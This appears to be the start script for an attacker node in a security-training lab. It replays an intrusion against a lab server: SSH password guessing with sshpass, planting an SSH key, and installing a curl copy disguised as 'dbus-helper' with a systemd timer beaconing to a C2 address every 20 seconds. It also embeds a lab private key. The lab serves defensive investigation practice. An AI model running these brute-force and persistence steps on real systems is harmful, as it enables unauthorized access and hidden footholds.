# mallory: the attacker on the Internet (203.0.113.66). Its start script replays the intrusion this series
# investigates, against srv1 only, inside the lab: it guesses the deploy account's password over SSH, adds
# its own SSH key, drops a program and a systemd timer that calls c2 every 20 seconds, then keeps one SSH
# session open.
ip link set eth1 mtu 1500
ip addr add 203.0.113.66/24 dev eth1 2>/dev/null
ip route replace 192.168.0.0/16 via 203.0.113.1

ln -sf /opt/defense-tests/defense-test-soc /usr/local/bin/defense-test-soc   # the Tests panel's defense tests
mkdir -p /root/.ssh && chmod 700 /root/.ssh
cat > /root/.ssh/id_ed25519 <<'KEY'
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAWTBxUrrj2PbT+RPGc1DSE4wDWtHRLIfgfifnfxyJpewAAAKDo9DkP6PQ5
DwAAAAtzc2gtZWQyNTUxOQAAACAWTBxUrrj2PbT+RPGc1DSE4wDWtHRLIfgfifnfxyJpew
AAAECS7OAwCsjCmxQ/oJ3Q4yAEf9v3o6uUZInc5qwyefdd5BZMHFSuuPY9tP5E8ZzUNITj
ANa0dEsh+B+J+d/HIml7AAAAGm1hbGxvcnkgKGxhYiBhdHRhY2tlciBrZXkpAQID
-----END OPENSSH PRIVATE KEY-----
KEY
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBZMHFSuuPY9tP5E8ZzUNITjANa0dEsh+B+J+d/HIml7 deploy@build-runner' > /root/.ssh/id_ed25519.pub
chmod 600 /root/.ssh/id_ed25519

cat > /root/intrusion.sh <<'SH'
#!/bin/bash
# The intrusion, step by step. Runs once, when the lab starts.
t=192.168.20.10
o=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ConnectTimeout=5)
log() { echo "$(date -u +%FT%TZ) $*" >> /root/intrusion.log; }
# wait for srv1's SSH server
for i in $(seq 90); do nc -z -w1 $t 22 2>/dev/null && break; sleep 2; done
# 1. guess deploy's password from a short list, one try every few seconds
for pw in 123456 password deploy changeme deploy2026; do
  for try in 1 2 3 4 5 6; do
    out=$(sshpass -p "$pw" ssh "${o[@]}" -o PreferredAuthentications=password -o PubkeyAuthentication=no deploy@$t true 2>&1); rc=$?
    # 255 with no "denied" means sshd refused the connection itself (its per-address penalty): wait, try again
    if [ $rc = 255 ] && ! grep -q denied <<<"$out"; then sleep 8; continue; fi
    break
  done
  log "tried password '$pw': rc=$rc"
  [ $rc = 0 ] && break
  sleep 3
done
[ $rc = 0 ] || { log "gave up"; exit 1; }
P=(sshpass -p "$pw" ssh "${o[@]}" -o PreferredAuthentications=password -o PubkeyAuthentication=no deploy@$t)
# 2. look around, then add our key so we no longer need the password
"${P[@]}" 'id; uname -n; sudo -n true && echo "sudo without a password"' >> /root/intrusion.log 2>&1
"${P[@]}" "mkdir -p ~/.ssh && chmod 700 ~/.ssh && echo '$(cat /root/.ssh/id_ed25519.pub)' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys"
K=(ssh "${o[@]}" -i /root/.ssh/id_ed25519 deploy@$t)
sleep 2
# 3. drop a program (a renamed copy of curl, so nothing harmful exists in the lab) and a timer that runs it
"${K[@]}" 'sudo install -m 755 /usr/bin/curl /usr/local/sbin/dbus-helper'
"${K[@]}" 'sudo tee /etc/systemd/system/dbus-helper.service >/dev/null' <<'UNIT'
[Unit]
Description=D-Bus session helper

[Service]
Type=oneshot
ExecStart=-/usr/local/sbin/dbus-helper -s -m 18 -o /dev/null -A "Mozilla/5.0" http://203.0.113.99:8080/api/v1/poll?id=srv1
UNIT
"${K[@]}" 'sudo tee /etc/systemd/system/dbus-helper.timer >/dev/null' <<'UNIT'
[Unit]
Description=D-Bus session helper timer

[Timer]
OnActiveSec=5s
OnUnitActiveSec=20s
AccuracySec=1s

[Install]
WantedBy=timers.target
UNIT
"${K[@]}" 'sudo systemctl daemon-reload'
"${K[@]}" 'sudo systemctl enable --now dbus-helper.timer'
log "persistence installed"
# 4. keep a session open, as an attacker at a keyboard would
log "holding a session"
exec "${K[@]}" 'exec sleep 86400'
SH
chmod 700 /root/intrusion.sh
systemctl is-active --quiet intrusion.service || systemd-run --quiet --unit=intrusion /root/intrusion.sh
true
